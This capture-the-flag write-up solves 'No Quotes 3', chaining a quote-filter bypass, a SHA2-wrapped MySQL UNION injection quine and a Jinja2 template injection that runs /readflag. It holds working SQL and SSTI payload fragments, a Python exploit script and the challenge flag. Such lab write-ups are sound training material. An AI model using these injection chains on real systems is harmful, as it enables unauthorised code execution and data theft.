# No Quotes 3 - Writeup

**Category:** Web
**Points:** 500
**Solves:** 0 (until now!)
**Author:** SteakEnthusiast
**Flag:** `uoftctf{r3cuR510n_7h30R3M_m0M3n7}`

## TL;DR

SQL injection using backslash escaping + a self-referential SQL "quine" that computes its own SHA256 hash + Server-Side Template Injection (SSTI) to run `/readflag`.

This challenge is the final boss of the "No Quotes" trilogy. It combines everything from parts 1 and 2, then adds SHA256 hashing to make you cry.

---

## The Challenge

We get a Flask login page. The description hints:

> "Unless it's from 'Go Go Squid!', no quotes are allowed here!"
> "Now complete with a double check for extra security AND **proper hashing**!"

That "proper hashing" is the killer. Let's see why.

---

## Looking at the Code

### The WAF (Web Application Firewall)

```python
def waf(value: str) -> bool:
    blacklist = ["'", '"', "."]
    return any(char in value for char in blacklist)
```

No single quotes, no double quotes, AND no periods. Great.

### The Login Logic

```python
query = (
    "SELECT username, password FROM users "
    f"WHERE username = ('{username}') AND password = ('{password}')"
)
# ... execute query, get row ...

if not username == row[0] or not hashlib.sha256(password.encode()).hexdigest() == row[1]:
    return "Invalid credentials"

session["user"] = row[0]
```

Two checks must pass:
1. `username == row[0]` - Our input must match what the DB returns
2. `sha256(password) == row[1]` - SHA256 of our password must match what the DB returns

That second check is the nightmare. In No Quotes 1 and 2, you just needed `password == row[1]`. Now they hash it first.

### The SSTI Vulnerability

```python
@app.get("/home")
def home():
    return render_template_string(open("templates/home.html").read() % session["user"])
```

If we can control `session["user"]`, we get Server-Side Template Injection. The template has `%s` which gets replaced with our username, then Jinja2 processes it. Classic RCE waiting to happen.

### The Goal

There's a `/readflag` SUID binary that reads the flag. We need to:
1. Bypass the WAF (no quotes or periods)
2. Pass the SQL injection through the double-check (including the SHA256!)
3. Set our session to an SSTI payload
4. Execute `/readflag`

---

## The Attack Plan

### Step 1: Bypassing Quotes with Backslash

This trick is from No Quotes 1. In MySQL, backslash escapes the next character. If username ends with `\`:

```sql
WHERE username = ('payload\') AND password = ('...')
```

The `\'` escapes the closing quote! MySQL thinks the string continues until the NEXT quote (in the password field). So everything between becomes one big string, and our password field becomes raw SQL.

### Step 2: The Quine Problem

With UNION SELECT, we can return whatever we want:

```
password = ) UNION SELECT 0x<ssti_hex>, 0x<hash_hex>-- -
```

This gives us `row[0] = SSTI_payload` and `row[1] = hash`.

**But here's the problem:** We need `sha256(password) == row[1]`.

Our password IS the injection string. So we need:
```
sha256(") UNION SELECT 0x..., 0x{HASH}-- -") == HASH
```

See it? The hash appears INSIDE the string we're hashing. This is called a **quine** - something that outputs itself. For SHA256, this seems impossible because any tiny change completely scrambles the output (the "avalanche effect").

I spent hours banging my head against this. Iterating doesn't converge. Brute forcing is hopeless (2^256 possibilities). I was stuck.

### Step 3: The Breakthrough - Reading No Quotes 2

Then I checked the No Quotes 2 writeup and found the magic trick: **MySQL's REPLACE and HEX functions can create a self-referential query!**

The template:
```sql
) UNION SELECT 0x<username>, REPLACE(0x#, 0x23, HEX(0x#))-- -
```

Where `#` (hex 0x23) is a placeholder. Here's how it works:

1. Take this template, call it `S`
2. Hex-encode `S` to get `DATA`
3. Replace `#` with `DATA` in `S` to get final password
4. When MySQL evaluates `REPLACE(0xDATA, 0x23, HEX(0xDATA))`:
   - It takes `DATA` as bytes
   - Replaces `#` with `HEX(DATA)`
   - Returns... the original password string!

It's like SQL inception. The query reconstructs itself.

### Step 4: Adding SHA256 to the Quine

No Quotes 2 just needed `password == row[1]`. We need `sha256(password) == row[1]`.

The fix? **Wrap the quine in SHA2()!**

```sql
) UNION SELECT 0x<username>, SHA2(REPLACE(0x#, 0x23, HEX(0x#)), 256)-- -
```

Now:
- `REPLACE(...)` reconstructs our password bytes
- `SHA2(..., 256)` computes the SHA256 hash
- MySQL's SHA2 output == Python's sha256 output (same algorithm!)
- The check `sha256(password) == row[1]` passes!

Mind = blown.

### Step 5: The SSTI Payload (No Quotes, No Periods)

We need to execute `/readflag` via Jinja2 SSTI, but we can't use quotes or periods.

Normal payload:
```jinja2
{{os.popen('/readflag').read()}}
```

That has quotes AND periods. Nope.

The solution uses `lipsum|string` which gives us `<function generate_lorem_ipsum at 0x...>`. We can extract characters by index:

```python
lipsum|string = "<function generate_lorem_ipsum at 0x...>"
# Index 0='<', 1='f', 5='t', 6='i', 7='o', etc.
```

Then use `~` for concatenation and `|attr()` for attribute access.

The full payload builds strings like `__globals__`, `popen`, `/readflag` character by character. It's ugly as sin but works:

```jinja2
{%set p=lipsum|string%}{%set d=dict|string%}{%set u=p[18]%}...
{{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}
```

(I won't paste the whole thing - it's 629 characters of pure chaos)

---

## The Final Exploit

```python
import requests
import hashlib

# SSTI payload (no quotes, no periods) - builds /readflag execution
SSTI_PAYLOAD = '{%set p=lipsum|string%}...(truncated)...{{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}'

# Username = SSTI + backslash (for SQL escape trick)
username = SSTI_PAYLOAD + '\\'
username_hex = username.encode().hex().upper()

# SQL quine template with SHA2
S = f") UNION SELECT 0x{username_hex}, SHA2(REPLACE(0x#, 0x23, HEX(0x#)), 256)-- -"
DATA = S.encode().hex().upper()
password = S.replace("#", DATA)

# Send it!
session = requests.Session()
response = session.post("https://no-quotes-3.chals.uoftctf.org/login", data={
    "username": username,
    "password": password
})

# Visit /home?b=1 (the b=1 provides the 'b' character for our SSTI payload)
home = session.get("https://no-quotes-3.chals.uoftctf.org/home?b=1")
print(home.text)  # Flag!
```

Output:
```
uoftctf{r3cuR510n_7h30R3M_m0M3n7}
```

---

## Why It Works - The Full Picture

Let me trace through what happens:

1. **We send:**
   - Username: `{SSTI_PAYLOAD}\`
   - Password: `) UNION SELECT 0x..., SHA2(REPLACE(0x..., 0x23, HEX(0x...)), 256)-- -`

2. **SQL Query becomes:**
   ```sql
   WHERE username = ('{SSTI}\') AND password = (') UNION SELECT ...-- -')
   ```

   The `\'` escapes the quote, so MySQL sees:
   - Username string: `{SSTI}\') AND password = (` (garbage, matches nothing)
   - Then our UNION SELECT runs

3. **UNION SELECT returns:**
   - `row[0]` = Our SSTI payload with backslash
   - `row[1]` = SHA2 of the self-reconstructed password

4. **Python checks:**
   - `username == row[0]`: `"{SSTI}\" == "{SSTI}\"` ✓
   - `sha256(password) == row[1]`: The quine makes this work! ✓

5. **Login succeeds!** `session["user"]` = SSTI payload

6. **Visit /home?b=1:**
   - Template renders with our SSTI payload
   - Jinja2 executes it
   - `/readflag` runs
   - Flag appears!

---

## Key Takeaways

1. **SQL quines are real** - You can make SQL that outputs itself using REPLACE/HEX
2. **SHA256 quines are possible** - By computing SHA2 of the self-referential output
3. **Chained vulnerabilities** - SQLi alone wasn't enough, needed SSTI too
4. **Filter bypasses** - Backslash escaping beats quote filters, character extraction beats period filters
5. **Read previous challenges** - No Quotes 2's writeup was the key to solving No Quotes 3

The flag `r3cuR510n_7h30R3M_m0M3n7` (recursion theorem moment) is a nod to the recursion theorem from computability theory - the theoretical foundation that makes quines possible.

---

## Files

- `exploit.py` - Full exploit script
- `src/app.py` - Vulnerable application
- `analysis.md` - My notes while solving

---

## References

- [SQL Quines](https://www.netspi.com/blog/technical/network-penetration-testing/hacking-sql-server-procedures-part-4-enumerating-domain-accounts/)
- [Jinja2 SSTI Payloads](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection/jinja2-ssti)
- [No Quotes 2 Writeup](../no_quotes_2/no_quotes_2_writeup.md)

GG! This was an absolute beast of a challenge. 10/10 would recurse again.
